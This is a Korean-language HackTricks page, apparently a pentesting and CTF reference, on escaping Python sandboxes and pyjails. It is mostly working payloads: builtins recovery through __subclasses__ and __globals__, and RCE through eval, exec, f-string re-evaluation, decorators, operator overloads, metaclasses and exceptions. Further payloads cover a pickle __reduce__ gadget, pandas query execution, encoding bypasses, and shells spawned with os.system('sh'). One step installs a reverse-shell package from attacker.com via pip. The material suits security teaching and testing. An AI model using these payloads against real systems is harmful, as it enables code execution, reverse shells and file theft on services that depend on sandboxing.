# Python sandbox 우회

{{#include ../../../banners/hacktricks-training.md}}

Python sandbox 보호를 우회하고 임의의 명령을 실행하는 몇 가지 트릭입니다.<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## 명령 실행 라이브러리

먼저 이미 import된 라이브러리로 코드를 직접 실행할 수 있는지, 아니면 다음 라이브러리 중 하나를 import할 수 있는지 확인해야 합니다:

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

Remember that _**open**_ 및 _**read**_ 함수는 python sandbox 내의 **파일을 읽고**, sandbox를 **bypass**하기 위해 **실행**할 수 있는 코드를 작성하는 데 유용합니다.

> [!CAUTION] > **Python2 input()** 함수는 프로그램이 충돌하기 전에 python 코드를 실행할 수 있습니다.

Python은 먼저 현재 디렉터리에서 라이브러리를 **로드**하려고 합니다(다음 명령은 python이 모듈을 어디에서 로드하는지 출력합니다): `python3 -c 'import sys; print(sys.path)'`

![Bypass Python sandboxes - Command Execution Libraries: Python은 먼저 현재 디렉터리에서 라이브러리를 로드하려고 합니다(다음 명령은 python이 모듈을 어디에서 로드하는지 출력합니다...](<../../../images/image (559).png>)

## 기본 설치된 python 패키지로 pickle sandbox 우회하기

### 기본 패키지

사전 설치된 패키지 **목록**은 여기에서 확인할 수 있습니다: [https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
pickle을 사용하면 시스템에 설치된 **임의의 라이브러리를 import**하도록 python 환경을 만들 수 있습니다.\
예를 들어, 다음 pickle을 로드하면 pip 라이브러리를 import하여 사용합니다:

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

pickle 작동 방식에 대한 자세한 내용은 여기에서 확인하세요: [https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/).<sup>[[16]](#references)</sup>

### Pip 패키지

**@isHaacK**가 공유한 트릭

`pip` 또는 `pip.main()`에 접근할 수 있다면 임의의 패키지를 설치하고 다음을 호출해 reverse shell을 얻을 수 있습니다:

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

reverse shell을 생성하기 위한 패키지는 여기에서 다운로드할 수 있습니다. 사용하기 전에 **압축을 풀고 `setup.py`를 수정하여 reverse shell에 사용할 IP를 입력해야 합니다**.

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> 이 패키지의 이름은 `Reverse`입니다. 하지만 reverse shell을 종료하면 나머지 설치가 실패하도록 특별히 제작되었으므로, 나갈 때 **서버에 추가 Python 패키지가 설치된 상태로 남지 않습니다**.

## Python 표현식 평가 프로브

입력이 Python 표현식으로 평가되는 것처럼 보일 때, `str()`을 무해하게 호출하면 결과가 그대로 반영되는 것이 아니라 실제로 실행되는지 확인하는 데 도움이 됩니다. 주입 컨텍스트에 맞게 양쪽의 따옴표를 조정하세요:<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

이 probe만으로 임의의 문장이나 운영체제 명령을 실행할 수 있다고 단정하지 마세요. sink가 제한된 표현식 언어만 제공할 수도 있습니다.

관련 웹 진입점: [server-side template injection](../../../pentesting-web/ssti-server-side-template-injection/README.md) 및 [deserialization](../../../pentesting-web/deserialization/README.md).

## Python 코드 Eval

> [!WARNING]
> exec는 여러 줄 문자열과 ";"를 허용하지만 eval은 허용하지 않습니다(walrus operator 확인).

특정 문자가 금지된 경우 **hex/octal/B64** 표현을 사용해 제한을 **bypass**할 수 있습니다:

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### F-string 재평가 sink

또 다른 매우 흔한 버그는 **공격자가 제어하는 데이터를 문자열에 삽입한 다음, 그 문자열을 f-string으로 평가하는 것**입니다. 이는 **Jinja/SSTI가 아닙니다**. 두 번째 평가 단계에서 Python 인터프리터 자체가 `{...}` 안에 배치된 모든 것을 실행합니다:<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

따라서 중괄호, 따옴표, 점, 밑줄, 괄호가 허용된다면 다음과 같은 payload는 보통 command execution을 가능하게 합니다:

```python
{__import__("os").popen("id").read()}
```

공백이나 shell 메타문자가 필터링된다면, 명령어를 Base64로 인코딩한 뒤 표현식 내부에서 디코딩하세요:

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

유용한 탐색 패턴:

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- 사용자 데이터를 사용해 템플릿을 만든 다음, 재구성된 문자열에 `eval`, `exec` 또는 `compile`을 호출하는 코드
- 정규식으로 문자를 검사하지만 `{}`와 따옴표는 허용하는 XML/JSON 핸들러

`request.data`에서 원시 XML/바이트를 파싱하는 Flask endpoint 뒤에 sink가 있다면, `curl -d`의 기본값은 `application/x-www-form-urlencoded`이므로 `request.data`가 비어 있을 수 있다는 점을 기억하세요. 대신 **non-form** content type을 사용하세요:

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### Python 코드를 eval할 수 있는 다른 라이브러리

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

PDF 생성기의 실제 sandboxed evaluator 탈출 사례도 참고하세요.

- ReportLab/xhtml2pdf의 triple-bracket [[[...]]] 표현식 평가 → RCE (CVE-2023-33733). 평가된 속성(예: 글꼴 색상)을 통해 rl_safe_eval에서 function.__globals__와 os.system에 접근하고, 렌더링이 안정적으로 유지되도록 유효한 값을 반환합니다.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## 연산자와 간단한 트릭 ∎

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## 암묵적 속성 읽기로서의 구조적 패턴 매칭

Python 3.10+에서 클래스 패턴은 먼저 `isinstance(subject, Class)`를 확인합니다. 위치 패턴의 경우 Python은 `Class.__match_args__`를 통해 위치를 매핑하고 내부적으로 subject에서 해당 속성들을 읽습니다.<sup>[[18]](#references)</sup>

`ast.Attribute` 읽기나 `getattr()` 호출만 거부하는 AST 필터는 이 `ast.MatchClass` 경로를 놓칠 수 있습니다. 이 방법을 사용하려면 `match/case`가 허용되어야 하고 `__match_args__`를 변경할 수 있는 매칭 대상 클래스가 있어야 합니다. 검사 대상 객체가 동일한 제한을 적용하는 proxy로 래핑되어 있다면 우회가 되지 않습니다.<sup>[[17]](#references)</sup>

예를 들어, 노출된 builtins에 `__build_class__`가 없어도 `namedtuple()`로 mutable 클래스를 만들 수 있습니다. 리터럴 dunder 문자열이 필터링된다면 런타임에 이름을 구성하면 됩니다. 아래 패턴은 제출된 속성 문법으로 읽지 않고 `__reduce_ex__`를 가져옵니다. 보고된 sandbox에서는 프로토콜 4를 사용했을 때 재구성 레시피의 첫 번째 요소로 실제 Python 함수인 `copyreg.__newobj__`가 반환되었습니다.<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

두 번째 클래스 패턴은 `__globals__`를 읽기 전에 해당 실제 함수와 일치해야 합니다. 보고된 `_safe_type()` 대체 구현은 `type(lambda: None)`에 대한 **변경 가능한 함수 타입 프록시**를 반환했고, 이 프록시는 함수 인스턴스 검사도 통과했습니다. 이렇게 안전하지 않은 프록시 동작을 통해서만 다음 단계에서 원래 `__builtins__` 딕셔너리와 그 안의 `__import__` 항목을 노출할 수 있습니다. 실제 불변 함수 타입은 이런 방식으로 수정할 수 없습니다. 이후 import 및 명령 실행 프리미티브는 [builtins recovery](#builtins)를 참조하세요.<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## 인코딩을 통한 보호 우회 (UTF-7)

[**이 writeup**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)에서는 UFT-7을 사용해 겉보기에는 sandbox인 환경 내부에서 임의의 python 코드를 로드하고 실행합니다:<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

다른 encoding을 사용해서도 우회할 수 있습니다. 예를 들어 `raw_unicode_escape` 및 `unicode_escape`가 있습니다.

## 호출 없이 Python 실행

**호출을 허용하지 않는** Python jail 안에 있더라도 **임의의 함수, 코드** 및 **명령어**를 실행할 수 있는 방법이 있습니다.

### [decorators](https://docs.python.org/3/glossary.html#term-decorator)를 이용한 RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### RCE 객체 생성 및 오버로딩

**클래스를 선언**하고 해당 클래스의 **객체를 생성**할 수 있다면, **직접 호출하지 않아도** **트리거될 수 있는** 다양한 메서드를 **작성하거나 덮어쓸 수 있습니다**.

#### 사용자 정의 클래스로 RCE

일부 **클래스 메서드**를 수정하면(기존 클래스 메서드를 덮어쓰거나 새 클래스를 만들어) 메서드를 직접 호출하지 않고도 **트리거될 때** 임의의 코드를 **실행하게 만들 수 있습니다**.

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### [metaclasses](https://docs.python.org/3/reference/datamodel.html#metaclasses)을 사용해 객체 생성하기

메타클래스를 사용하면 대상 클래스를 메타클래스로 하는 새 클래스를 만들어, **생성자를 직접 호출하지 않고도** 클래스의 인스턴스를 만들 수 있습니다.<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### 예외를 사용해 객체 생성하기

**예외가 발생하면** 생성자를 직접 호출하지 않아도 **Exception** 객체가 **생성됩니다** ([**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)의 트릭):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### 추가 RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### builtins help & license로 파일 읽기

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## 내장 함수

- [**python2의 내장 함수**](https://docs.python.org/2/library/functions.html)
- [**python3의 내장 함수**](https://docs.python.org/3/library/functions.html)

**`__builtins__`** 객체에 접근할 수 있다면 라이브러리를 import할 수 있습니다 (마지막 섹션에 나온 다른 문자열 표현을 사용할 수도 있습니다):

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### 내장 함수 없음

`__builtins__`가 없으면 어떤 것도 import할 수 없고 파일을 읽거나 쓸 수도 없습니다. `open`, `import`, `print` 같은 **모든 전역 함수**가 **로드되지 않기 때문입니다**.\
하지만 **기본적으로 Python은 메모리에 많은 모듈을 import합니다**. 이러한 모듈은 무해해 보일 수 있지만, 그중 일부는 내부에서 **위험한** 기능도 import하며, 이를 이용해 **임의 코드 실행**까지 할 수 있습니다.<sup>[[4]](#references)[[5]](#references)</sup>

다음 예제에서는 로드된 "**무해한**" 모듈을 **악용**해 내부의 **위험한** **기능**에 **접근**하는 방법을 확인할 수 있습니다.

**Python2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### Python3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

수십/**수백** 개의 **위치**에서 **builtins**를 찾을 수 있는 [**더 큰 함수가 아래에 있습니다**](#recursive-search-of-builtins-globals).

#### Python2 and Python3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### Builtins payloads

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## 전역 변수와 지역 변수

**`globals`**와 **`locals`**를 확인하면 접근할 수 있는 항목을 파악하는 데 도움이 됩니다.

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
```

[**아래에는 더 큰 함수가 있습니다**](#recursive-search-of-builtins-globals). 이 함수로 **globals**를 찾을 수 있는 수십/**수백** 개의 **위치**를 찾을 수 있습니다.

## 임의 코드 실행 찾기

여기서는 **로드된 더 위험한 기능을 더 많이** 쉽게 찾고, 더 신뢰할 수 있는 exploit을 제안하는 방법을 설명하겠습니다.

#### 우회 기법으로 subclasses에 접근하기

이 기법에서 가장 민감한 부분 중 하나는 **기본 클래스의 subclasses에 접근**할 수 있어야 한다는 것입니다. 이전 예시에서는 `''.__class__.__base__.__subclasses__()`를 사용했지만, **다른 방법도 있습니다**:

```python
#You can access the base from mostly anywhere (in regular conditions)
"".__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__base__.__subclasses__()
().__class__.__base__.__subclasses__()
(1).__class__.__base__.__subclasses__()
bool.__class__.__base__.__subclasses__()
print.__class__.__base__.__subclasses__()
open.__class__.__base__.__subclasses__()
defined_func.__class__.__base__.__subclasses__()

#You can also access it without "__base__" or "__class__"
# You can apply the previous technique also here
"".__class__.__bases__[0].__subclasses__()
"".__class__.__mro__[1].__subclasses__()
"".__getattribute__("__class__").mro()[1].__subclasses__()
"".__getattribute__("__class__").__base__.__subclasses__()

# This can be useful in case it is not possible to make calls (therefore using decorators)
().__class__.__class__.__subclasses__(().__class__.__class__)[0].register.__builtins__["breakpoint"]() # From https://github.com/salvatore-abello/python-ctf-cheatsheet/tree/main/pyjails#no-builtins-no-mro-single-exec

#If attr is present you can access everything as a string
# This is common in Django (and Jinja) environments
(''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')()|attr('__getitem__')(132)|attr('__init__')|attr('__globals__')|attr('__getitem__')('popen'))('cat+flag.txt').read()
(''|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')(1)|attr('\x5f\x5fsubclasses\x5f\x5f')()|attr('\x5f\x5fgetitem\x5f\x5f')(132)|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('popen'))('cat+flag.txt').read()
```

### 위험한 라이브러리가 로드되었는지 확인하기

예를 들어 **`sys`** 라이브러리로 **임의의 라이브러리를 import**할 수 있다는 것을 알고 있다면, 내부에서 sys를 import한 **로드된 모든 모듈**을 검색할 수 있습니다:

```python
[ x.__name__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "sys" in x.__init__.__globals__ ]
['_ModuleLock', '_DummyModuleLock', '_ModuleLockManager', 'ModuleSpec', 'FileLoader', '_NamespacePath', '_NamespaceLoader', 'FileFinder', 'zipimporter', '_ZipImportResourceReader', 'IncrementalEncoder', 'IncrementalDecoder', 'StreamReaderWriter', 'StreamRecoder', '_wrap_close', 'Quitter', '_Printer', 'WarningMessage', 'catch_warnings', '_GeneratorContextManagerBase', '_BaseExitStack', 'Untokenizer', 'FrameSummary', 'TracebackException', 'CompletedProcess', 'Popen', 'finalize', 'NullImporter', '_HackedGetData', '_localized_month', '_localized_day', 'Calendar', 'different_locale', 'SSLObject', 'Request', 'OpenerDirector', 'HTTPPasswordMgr', 'AbstractBasicAuthHandler', 'AbstractDigestAuthHandler', 'URLopener', '_PaddedFile', 'CompressedValue', 'LogRecord', 'PercentStyle', 'Formatter', 'BufferingFormatter', 'Filter', 'Filterer', 'PlaceHolder', 'Manager', 'LoggerAdapter', '_LazyDescr', '_SixMetaPathImporter', 'MimeTypes', 'ConnectionPool', '_LazyDescr', '_SixMetaPathImporter', 'Bytecode', 'BlockFinder', 'Parameter', 'BoundArguments', 'Signature', '_DeprecatedValue', '_ModuleWithDeprecations', 'Scrypt', 'WrappedSocket', 'PyOpenSSLContext', 'ZipInfo', 'LZMACompressor', 'LZMADecompressor', '_SharedFile', '_Tellable', 'ZipFile', 'Path', '_Flavour', '_Selector', 